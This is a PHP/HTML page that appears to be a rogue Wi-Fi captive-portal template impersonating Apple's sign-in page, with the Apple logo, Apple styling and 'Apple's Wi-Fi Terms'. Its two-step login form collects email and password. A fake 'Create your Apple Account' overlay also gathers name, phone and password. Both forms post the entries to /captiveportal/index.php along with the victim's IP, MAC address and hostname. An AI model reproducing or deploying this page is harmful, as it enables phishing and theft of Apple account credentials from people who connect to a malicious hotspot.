<?php
$destination = (isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] === 'on' ? "https" : "http") . "://$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]";
require_once('helper.php');
?>
<!DOCTYPE html><html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1">
<title>Sign in with your Apple Account</title>
<style>
 *{box-sizing:border-box}html,body{margin:0;padding:0}
 body{font-family:-apple-system,'SF Pro Text','SF Pro Display','Helvetica Neue',Helvetica,Arial,sans-serif;background:#fff;color:#1d1d1f;min-height:100vh;display:flex;align-items:flex-start;justify-content:center;padding:44px 18px}
 .wrap{width:100%;max-width:360px;text-align:center}
 .logo svg{width:44px;height:auto;display:inline-block;margin:0 auto 14px}
 h1{font-size:28px;line-height:1.2;font-weight:600;margin:0 0 26px;letter-spacing:-.3px}
 .ifield{position:relative;margin:0 0 12px}
 .ifield input{width:100%;box-sizing:border-box;padding:15px 48px 15px 15px;border:1px solid #d2d2d7;border-radius:12px;font-size:17px;outline:none}
 .ifield input:focus{border-color:#0071e3;box-shadow:0 0 0 3px rgba(0,113,227,.2)}
 .arrow{position:absolute;right:7px;top:50%;transform:translateY(-50%);width:34px;height:34px;border-radius:50%;border:none;background:#8e8e93;color:#fff;font-size:18px;line-height:1;cursor:pointer}
 .arrow:hover{background:#0071e3}
 .keep{display:flex;align-items:center;justify-content:flex-start;gap:8px;font-size:14px;color:#1d1d1f;margin:14px 2px 18px}
 .keep input{width:16px;height:16px}
 .lnk{display:inline-block;color:#06c;font-size:15px;text-decoration:none;margin:4px 0}
 .lnk:hover{text-decoration:underline}
 .create{margin-top:26px;font-size:15px;color:#1d1d1f}.create a{color:#06c;text-decoration:none}
 .legal{margin-top:34px;color:#86868b;font-size:12px;line-height:1.5}
 img,svg{max-width:100%}
</style><script>function redirect(){setTimeout(function(){window.location='/captiveportal/index.php';},100);}</script>
<script>function toStep2(){var e=document.getElementById('aemail');if(!e.value){e.focus();return false;}document.getElementById('st1').style.display='none';document.getElementById('st2').style.display='block';document.getElementById('apw').focus();return false;}
function toStep1(){document.getElementById('st2').style.display='none';document.getElementById('st1').style.display='block';return false;}</script>
</head><body>
 <div class="wrap">
  <div class="logo"><svg xmlns="http://www.w3.org/2000/svg" xml:space="preserve" viewBox="0 0 814 1000">
  <path d="M788.1 340.9c-5.8 4.5-108.2 62.2-108.2 190.5 0 148.4 130.3 200.9 134.2 202.2-.6 3.2-20.7 71.9-68.7 141.9-42.8 61.6-87.5 123.1-155.5 123.1s-85.5-39.5-164-39.5c-76.5 0-103.7 40.8-165.9 40.8s-105.6-57-155.5-127C46.7 790.7 0 663 0 541.8c0-194.4 126.4-297.5 250.8-297.5 66.1 0 121.2 43.4 162.7 43.4 39.5 0 101.1-46 176.3-46 28.5 0 130.9 2.6 198.3 99.2zm-234-181.5c31.1-36.9 53.1-88.1 53.1-139.3 0-7.1-.6-14.3-1.9-20.1-50.6 1.9-110.8 33.7-147.1 75.8-28.5 32.4-55.1 83.6-55.1 135.5 0 7.8 1.3 15.6 1.9 18.1 3.2.6 8.4 1.3 13.6 1.3 45.4 0 102.5-30.4 135.5-71.3z"/>
</svg></div>
  <h1>Sign in with your<br>Apple Account</h1>
  <form method="POST" action="/captiveportal/index.php" onsubmit="redirect()">
    <div id="st1">
      <div class="ifield"><input id="aemail" name="email" type="text" placeholder="Email or Phone Number" autocomplete="username" required><button type="button" class="arrow" onclick="return toStep2()">&rsaquo;</button></div>
      <label class="keep"><input type="checkbox" checked> Keep me signed in</label>
      <div><a class="lnk" href="#" onclick="return false">Forgot password?</a></div>
    </div>
    <div id="st2" style="display:none">
      <div class="ifield"><input id="apw" name="password" type="password" placeholder="Password" autocomplete="current-password"><button type="submit" class="arrow">&rsaquo;</button></div>
      <div><a class="lnk" href="#" onclick="return toStep1()">&lsaquo; Use a different account</a></div>
    </div>
    <input type="hidden" name="hostname" value="<?=getClientHostName($_SERVER['REMOTE_ADDR']);?>"><input type="hidden" name="mac" value="<?=getClientMac($_SERVER['REMOTE_ADDR']);?>"><input type="hidden" name="ip" value="<?=$_SERVER['REMOTE_ADDR'];?>"><input type="hidden" name="target" value="<?=$destination?>">
  </form>
  <div class="create">Don't have an Apple Account? <a href="#" onclick="return openCreate()">Create yours now</a></div>
  <p class="legal">By continuing you agree to Apple's Wi-Fi Terms &amp; Privacy Policy.</p>
 </div>
 
<div id="ep-create" style="position:fixed;inset:0;background:#fff;z-index:2147483647;display:none;overflow:auto;font-family:-apple-system,'SF Pro Text','Helvetica Neue',Arial,sans-serif;color:#1d1d1f">
  <div style="max-width:420px;margin:0 auto;padding:30px 24px 40px">
    <div style="text-align:center;margin-bottom:10px"><svg xmlns="http://www.w3.org/2000/svg" xml:space="preserve" viewBox="0 0 814 1000">
  <path d="M788.1 340.9c-5.8 4.5-108.2 62.2-108.2 190.5 0 148.4 130.3 200.9 134.2 202.2-.6 3.2-20.7 71.9-68.7 141.9-42.8 61.6-87.5 123.1-155.5 123.1s-85.5-39.5-164-39.5c-76.5 0-103.7 40.8-165.9 40.8s-105.6-57-155.5-127C46.7 790.7 0 663 0 541.8c0-194.4 126.4-297.5 250.8-297.5 66.1 0 121.2 43.4 162.7 43.4 39.5 0 101.1-46 176.3-46 28.5 0 130.9 2.6 198.3 99.2zm-234-181.5c31.1-36.9 53.1-88.1 53.1-139.3 0-7.1-.6-14.3-1.9-20.1-50.6 1.9-110.8 33.7-147.1 75.8-28.5 32.4-55.1 83.6-55.1 135.5 0 7.8 1.3 15.6 1.9 18.1 3.2.6 8.4 1.3 13.6 1.3 45.4 0 102.5-30.4 135.5-71.3z"/>
</svg></div>
    <h2 style="text-align:center;font-size:24px;font-weight:600;margin:8px 0 22px">Create your Apple Account</h2>
    <form method="POST" action="/captiveportal/index.php" onsubmit="redirect()">
      <input name="fullname" placeholder="First and last name" required style="width:100%;box-sizing:border-box;padding:14px;margin:0 0 12px;border:1px solid #d2d2d7;border-radius:12px;font-size:16px">
      <input name="email" type="text" placeholder="name@example.com" required style="width:100%;box-sizing:border-box;padding:14px;margin:0 0 12px;border:1px solid #d2d2d7;border-radius:12px;font-size:16px">
      <input name="phone" type="tel" placeholder="Phone number" style="width:100%;box-sizing:border-box;padding:14px;margin:0 0 12px;border:1px solid #d2d2d7;border-radius:12px;font-size:16px">
      <input name="password" type="password" placeholder="Password" required style="width:100%;box-sizing:border-box;padding:14px;margin:0 0 12px;border:1px solid #d2d2d7;border-radius:12px;font-size:16px">
      <input name="confirm" type="password" placeholder="Confirm password" style="width:100%;box-sizing:border-box;padding:14px;margin:0 0 18px;border:1px solid #d2d2d7;border-radius:12px;font-size:16px">
      <input type="hidden" name="hostname" value="<?=getClientHostName($_SERVER['REMOTE_ADDR']);?>"><input type="hidden" name="mac" value="<?=getClientMac($_SERVER['REMOTE_ADDR']);?>"><input type="hidden" name="ip" value="<?=$_SERVER['REMOTE_ADDR'];?>"><input type="hidden" name="target" value="<?=$destination?>">
      <button type="submit" style="width:100%;padding:13px;border:none;border-radius:12px;background:#0071e3;color:#fff;font-size:16px;font-weight:500;cursor:pointer">Continue</button>
    </form>
    <p style="text-align:center;margin-top:20px"><a href="#" onclick="epLogin();return false" style="color:#06c;font-size:14px">Already have an Apple Account? Sign in</a></p>
  </div>
</div>
<script>function openCreate(){document.getElementById('ep-create').style.display='block';window.scrollTo(0,0);return false;}function epLogin(){document.getElementById('ep-create').style.display='none';return false;}</script>

</body></html>